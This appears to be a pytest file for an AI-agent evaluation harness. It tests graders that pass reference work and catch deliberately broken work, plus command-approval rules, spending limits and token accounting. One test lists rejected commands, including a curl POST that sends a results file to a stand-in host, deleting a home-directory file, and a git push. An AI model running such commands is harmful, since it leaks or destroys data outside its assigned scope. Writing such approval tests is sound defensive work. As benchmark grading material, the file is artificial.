"""다이나믹 플로우 긴 과제 시험(evals/flow_sim/long): 채점 항목마다 맞는 예시는 통과, 틀린 예시는 적발. 가짜 모델만 쓴다."""

from __future__ import annotations

import json
import re
import sys
from pathlib import Path

import pytest

from ohbuba.models.fake import text_response

ROOT = Path(__file__).resolve().parents[1]
sys.path[:0] = [str(ROOT / "evals" / n) for n in ("flow_sim/long", "flow_sim", "phase1")] + [str(ROOT / "tests" / "flow_long_fixtures")]

import grade as gr  # noqa: E402
import lflow  # noqa: E402
import logref as lr  # noqa: E402
import long_run as lrun  # noqa: E402
import ref_tools as rt  # noqa: E402
import spec  # noqa: E402


def ctx(tmp_path, **kw):
    base = dict(fetch=lambda u: "CC BY page", judge=lambda n, q, m: (True, "인용"), min_bytes=1_000_000, tmp=tmp_path)
    return gr.Ctx(**{**base, **kw})


def by_n(items):
    return {i.n: i for i in items}


# ------------------------------------------------------------------ 기준 구현
@pytest.mark.parametrize("fmt", [f for f in lr.FORMATS] if hasattr(lr, "FORMATS") else list(spec.LOG_FORMATS))
def test_reference_parser_reads_its_own_samples(tmp_path, fmt):
    path, want = lr.write_sample(tmp_path, fmt, 1, size=200, corrupt=True)
    got = lr.aggregate_files([path])
    assert got["stats"]["parsed"] > 100 and got["stats"]["skipped"] > 0
    assert got["spikes"] and got["spikes"][0]["ip"] == "10.9.9.9"


# ------------------------------------------------------------------ 과제 2 채점
@pytest.fixture(scope="module")
def good_log(tmp_path_factory):
    d = tmp_path_factory.mktemp("log")
    return d, rt.good_log_workspace(d / "ws")


@pytest.mark.parametrize("stage", [1, 3])
def test_log_reference_tool_passes_all(good_log, tmp_path, stage):
    items = gr.grade("log", stage, good_log[1], ctx(tmp_path))
    assert [i.n for i in items] == list(range(1, 11))
    assert all(i.ok for i in items), [(i.n, i.detail) for i in items if not i.ok]


def edit(ws: Path, name: str, fn):
    p = ws / name
    p.write_text(fn(p.read_text(encoding="utf-8")), encoding="utf-8")


@pytest.mark.parametrize(("item", "mutate"), [
    (1, lambda ws: edit(ws, "REPORT.md", lambda t: re.sub(r"https://\S+", "", t))),
    (2, lambda ws: edit(ws, "gen.py", lambda t: t.replace("* 80", "* 1"))),
    (2, lambda ws: edit(ws, "gen.py", lambda t: t.replace('.replace(b"/p1", b"/p\\xff1", 2)', ""))),
    (3, lambda ws: edit(ws, "logtool.py", lambda t: t.replace("write()\nif args.follow", "Path(args.json).write_text('{}')\nif args.follow"))),
    (6, lambda ws: (ws / "logtool.py").write_text("import sys\nraise SystemExit(1)\n", encoding="utf-8")),
    (9, lambda ws: edit(ws, "REPORT.md", lambda t: t.replace("기준선", "처음"))),
    (10, lambda ws: (ws / "expected.json").unlink()),
])
def test_log_wrong_examples_are_caught(good_log, tmp_path, item, mutate):
    import shutil
    ws = tmp_path / "w"
    shutil.copytree(good_log[1], ws)
    mutate(ws)
    got = by_n(gr.grade("log", 1, ws, ctx(tmp_path)))
    assert not got[item].ok, got[item].detail


def test_log_tool_with_wrong_top_lists_fails_item8(good_log, tmp_path):
    import shutil
    ws = tmp_path / "w"
    shutil.copytree(good_log[1], ws)
    edit(ws, "logtool.py", lambda t: t.replace("json.dumps(logref.aggregate_files(paths))",
                                              "json.dumps({**logref.aggregate_files(paths), 'spikes': []})"))
    got = by_n(gr.grade("log", 1, ws, ctx(tmp_path)))
    assert not got[8].ok and "spikes" in got[8].detail and got[3].ok


def test_log_memory_limit_is_measured(good_log, tmp_path):
    import shutil
    ws = tmp_path / "w"
    shutil.copytree(good_log[1], ws)
    edit(ws, "logtool.py", lambda t: t.replace("paths = [", "HOG = bytearray(700 * 1024 * 1024); HOG[::4096] = b'x' * len(HOG[::4096])\npaths = ["))
    got = by_n(gr.grade("log", 1, ws, ctx(tmp_path)))
    assert not got[7].ok and "MB" in got[7].detail


def test_log_stage3_needs_parallel_resume_follow(good_log, tmp_path):
    import shutil
    ws = tmp_path / "w"
    shutil.copytree(good_log[1], ws)
    edit(ws, "logtool.py", lambda t: t.replace("write()\nif args.follow", "write()\nif False"))
    got = by_n(gr.grade("log", 3, ws, ctx(tmp_path)))
    assert not got[8].ok and "follow" in got[8].detail or "따라" in got[8].detail
    ws2 = tmp_path / "w2"
    shutil.copytree(good_log[1], ws2)
    edit(ws2, "logtool.py", lambda t: t.replace("write()\nif args.follow", "write()\nif args.workers > 1:\n    Path(args.json).write_text('{}')\nif args.follow"))
    assert not by_n(gr.grade("log", 3, ws2, ctx(tmp_path)))[8].ok


# ------------------------------------------------------------------ 과제 1 채점
def test_data_reference_passes_all(tmp_path):
    ws = rt.good_data_workspace(tmp_path / "ws")
    items = gr.grade("data", 1, ws, ctx(tmp_path))
    assert all(i.ok for i in items), [(i.n, i.detail) for i in items if not i.ok]


@pytest.mark.parametrize(("item", "mutate"), [
    (3, lambda ws: edit(ws, "REPORT.md", lambda t: t.replace("CC BY 4.0", "없음"))),
    (4, lambda ws: edit(ws, "run_all.py", lambda t: "raise SystemExit(1)\n" + t)),
    (5, lambda ws: edit(ws, "run_all.py", lambda t: "import random\n" + t.replace("0.012", "round(random.random(), 6)"))),
    (7, lambda ws: edit(ws, "REPORT.md", lambda t: t.replace("Bonferroni", "x").replace("보정", "y"))),
    (7, lambda ws: edit(ws, "run_all.py", lambda t: t.replace("adjusted_p", "q_x"))),
    (8, lambda ws: edit(ws, "run_all.py", lambda t: t.replace('"ci"', '"x"'))),
    (10, lambda ws: edit(ws, "REPORT.md", lambda t: t.replace("0.41", "0.77"))),
])
def test_data_wrong_examples_are_caught(tmp_path, item, mutate):
    ws = rt.good_data_workspace(tmp_path / "ws")
    mutate(ws)
    got = by_n(gr.grade("data", 1, ws, ctx(tmp_path)))
    assert not got[item].ok, got[item].detail


def test_data_prereg_without_alpha_in_first_commit_fails_item2(tmp_path):
    ws = rt.good_data_workspace(tmp_path / "ws", prereg=rt.PREREG.replace("유의수준", "x"))
    assert not by_n(gr.grade("data", 1, ws, ctx(tmp_path)))[2].ok
    short = rt.good_data_workspace(tmp_path / "s", prereg=rt.PREREG.replace("- H3: 범주별 비율이 다르다\n", ""))
    assert not by_n(gr.grade("data", 1, short, ctx(tmp_path)))[2].ok


def test_data_prereg_must_be_committed_before_analysis(tmp_path):
    ws = rt.good_data_workspace(tmp_path / "ws", prereg_first=False)
    got = by_n(gr.grade("data", 1, ws, ctx(tmp_path)))
    assert not got[1].ok
    assert by_n(gr.grade("data", 1, rt.good_data_workspace(tmp_path / "ok"), ctx(tmp_path)))[1].ok


def test_data_unopenable_source_fails_item3(tmp_path):
    ws = rt.good_data_workspace(tmp_path / "ws")
    assert not by_n(gr.grade("data", 1, ws, ctx(tmp_path, fetch=lambda u: None)))[3].ok


def test_data_judged_items_follow_blinded_judge_and_keep_quote(tmp_path):
    ws = rt.good_data_workspace(tmp_path / "ws")
    seen = []
    def judge(name, q, material):
        seen.append(material)
        return False, "근거 문장"
    got = by_n(gr.grade("data", 1, ws, ctx(tmp_path, judge=judge)))
    assert not got[6].ok and not got[9].ok and got[6].judged and got[9].quote == "근거 문장"
    assert all(m for m in seen) and not any(re.search(r"\b(solo|flow|방식 [ABD])\b", m) for m in seen)


def test_data_stage2_requires_sensitivity(tmp_path):
    ws = rt.good_data_workspace(tmp_path / "ws")
    assert not by_n(gr.grade("data", 2, ws, ctx(tmp_path)))[8].ok


# ------------------------------------------------------------------ 시도 상한, 승인 규칙, 토큰
def test_approval_rules_reject_outside_writes_and_pushes(tmp_path):
    rules = lrun.approval_rules(tmp_path / "ws")
    def decide(cmd):
        return next(a for rx, a in rules if re.search(rx, cmd))
    ws = str(tmp_path / "ws")
    assert decide(f"python run_all.py > {ws}/out.txt") == "approve"
    assert decide("pip install x") == "approve"
    assert decide("curl -s https://example.com/data.csv -o data.csv") == "approve"
    assert decide("rm ~/notes.txt") == "reject"
    assert decide("cp results.json /Users/someone/Desktop/") == "reject"
    assert decide("git push origin main") == "reject"
    assert decide("curl -X POST https://x.invalid -d @results.json") == "reject"
    assert decide("echo hi > ../escape.txt") == "reject"


def test_flow_limits_and_token_fields():
    calls = [{"purpose": "chat", "input_tokens": 10, "output_tokens": 5, "cached_tokens": 2, "cost_usd": 0.01}]
    flow = lflow.Flow(lambda p, c, s: lflow.AgentRun("답", 0.01, 1.0, calls), max_agents=2)
    flow.agents(["a", "b"])
    with pytest.raises(lflow.LimitReached):
        flow.agent("c")
    assert flow.stopped == "에이전트 수"
    assert lrun.token_totals([{"calls": calls}, {"calls": calls}], {"writes": [{"input_tokens": 1, "output_tokens": 1}]}) == \
        {"input_tokens": 21, "output_tokens": 11, "cached_tokens": 4}


def test_writer_prompt_lists_what_the_executor_gives():
    for name in ("TASK", "agent", "agents", "log", "result"):
        assert name in lflow.WRITER_SYSTEM
    assert "import" in lflow.WRITER_SYSTEM and "8" in lflow.WRITER_SYSTEM


def test_claimed_done_and_prune_big(tmp_path):
    assert lrun.claimed_done("끝\n완료: 예\n\n안내문") and not lrun.claimed_done("완료: 예\n다시 보니\n완료: 아니오") and not lrun.claimed_done("완료: 아니오")
    (tmp_path / "big.bin").write_bytes(b"x" * (lrun.BIG_FILE + 1))
    (tmp_path / "small.txt").write_text("s")
    gone = lrun.prune_big(tmp_path)
    assert gone[0]["path"] == "big.bin" and len(gone[0]["sha256"]) == 64
    assert not (tmp_path / "big.bin").exists() and (tmp_path / "small.txt").exists()


def test_summary_decision_rule():
    def rec(kind, stage, m, score, fd=False):
        return {"kind": kind, "stage": stage, "method": m, "score": score, "success": score >= 9, "false_done": fd}
    def data(*rows):
        return {"attempts": {f"{r['kind']}-{r['stage']}-{r['method']}": r for r in rows}}
    win = data(rec("data", 1, "A", 6), rec("data", 1, "B", 7), rec("data", 1, "D", 9))
    assert lrun.summary(win)["data"]["verdict"].startswith("흐름 효과 있음")
    tie = data(rec("data", 1, "A", 6), rec("data", 1, "B", 7), rec("data", 1, "D", 8))
    assert lrun.summary(tie)["data"]["verdict"] == "흐름 보류 제안"
    liar = data(rec("data", 1, "A", 6), rec("data", 1, "B", 7), rec("data", 1, "D", 9, True))
    assert lrun.summary(liar)["data"]["verdict"] == "흐름 보류 제안"
    easy = data(*(rec("log", s, "A", 10) for s in (1, 2, 3)))
    assert lrun.summary(easy)["log"]["verdict"] == "판정 불가(solo로 충분)"


# ------------------------------------------------------------------ 가짜 모델로 A, B, D 끝까지
class Fake:
    def __init__(self):
        self.writes = self.agent_calls = 0

    def complete(self, request):
        if request.messages[0].get("content") in (lflow.WRITER_SYSTEM, lrun.JUDGE_SYSTEM):
            if request.messages[0]["content"] == lrun.JUDGE_SYSTEM:
                return text_response('{"pass": false, "quote": "q"}', input_tokens=100, output_tokens=10)
            self.writes += 1
            return text_response("```python\nresult = agent(TASK)\n```", input_tokens=1000, output_tokens=100)
        self.agent_calls += 1
        return text_response("확인했습니다.\n완료: 예", input_tokens=1000, output_tokens=100)


@pytest.mark.parametrize("kind", ["data", "log"])
def test_a_b_d_run_to_the_end_with_tokens(tmp_path, monkeypatch, kind):
    monkeypatch.setattr(lrun.gr, "run", lambda *a, **k: (1, "시험에서는 실행하지 않음"))
    fake = Fake()
    runner = lrun.Runner(tmp_path / "out", model=fake, ctx=gr.Ctx(fetch=lambda u: None, judge=lambda *a: (False, "x"), tmp=tmp_path),
                         free_gb=lambda p: 100.0)
    out = runner.ladder(kind)
    assert "1단계에서 A가 실패" in out
    for m in ("A", "B", "D"):
        rec = runner.data["attempts"][f"{kind}-1-{m}"]
        assert rec["claimed_done"] and rec["false_done"] and len(rec["items"]) == 10
        assert rec["tokens"]["input_tokens"] > 0 and rec["tokens"]["output_tokens"] > 0
        assert rec["agents"][0]["calls"] and all("input_tokens" in c and "output_tokens" in c for c in rec["agents"][0]["calls"])
    assert runner.data["attempts"][f"{kind}-1-D"]["writes"][0]["input_tokens"] == 1000
    assert runner.data["attempts"][f"{kind}-1-B"]["agent_calls"] == 1
    assert fake.writes == 1 and fake.agent_calls == 3
    again = runner.ladder(kind)
    assert fake.agent_calls == 3 and again == out  # 끝난 시도는 다시 돌리지 않는다
    saved = (tmp_path / "out" / "results.json").read_text(encoding="utf-8")
    assert not re.search(r"/Users/|/var/folders/", saved)
    assert json.loads(saved)["attempts"]


def test_stops_on_low_disk_and_total_cap(tmp_path):
    low = lrun.Runner(tmp_path / "a", model=Fake(), free_gb=lambda p: 5.0)
    with pytest.raises(lrun.Stop, match="디스크"):
        low.attempt("log", 1, "A")
    capped = lrun.Runner(tmp_path / "b", model=Fake(), total_limit=0.01, free_gb=lambda p: 100.0)
    capped.spend("x", 0.02)
    with pytest.raises(lrun.Stop, match="전체 상한"):
        capped.attempt("log", 1, "A")


def test_spec_has_both_kinds_and_three_stages():
    assert spec.KINDS == ("data", "log")
    texts = {(k, s): spec.prompt(k, s) for k in spec.KINDS for s in (1, 2, 3)}
    assert len(set(texts.values())) == 6
    assert "--workers" in texts[("log", 3)] and "gzip" in texts[("log", 2)].lower() or "gz" in texts[("log", 2)]


def test_a_continues_with_gyesokhae_when_run_hits_time_limit(tmp_path):
    class Env:
        def __init__(self):
            self.statuses, self.said = [["time_limit"], ["time_limit"], []], []

        def metrics(self):
            return {"run_statuses": self.statuses[min(len(self.said), 2)]}

        def spent(self):
            return 0.1

        def say(self, text):
            self.said.append(text)
            return type("R", (), {"text": f"답{len(self.said)}"})()

    runner = lrun.Runner(tmp_path, model=Fake(), free_gb=lambda p: 100.0)
    env = Env()
    assert runner.continue_work(env, "첫 답", 5.0, 3600.0, runner.clock()) == "답2"
    assert env.said == ["계속해", "계속해"]
    env2 = Env()
    assert runner.continue_work(env2, "첫 답", 0.05, 3600.0, runner.clock()) == "첫 답"  # 시도 비용 상한이면 이어 가지 않는다
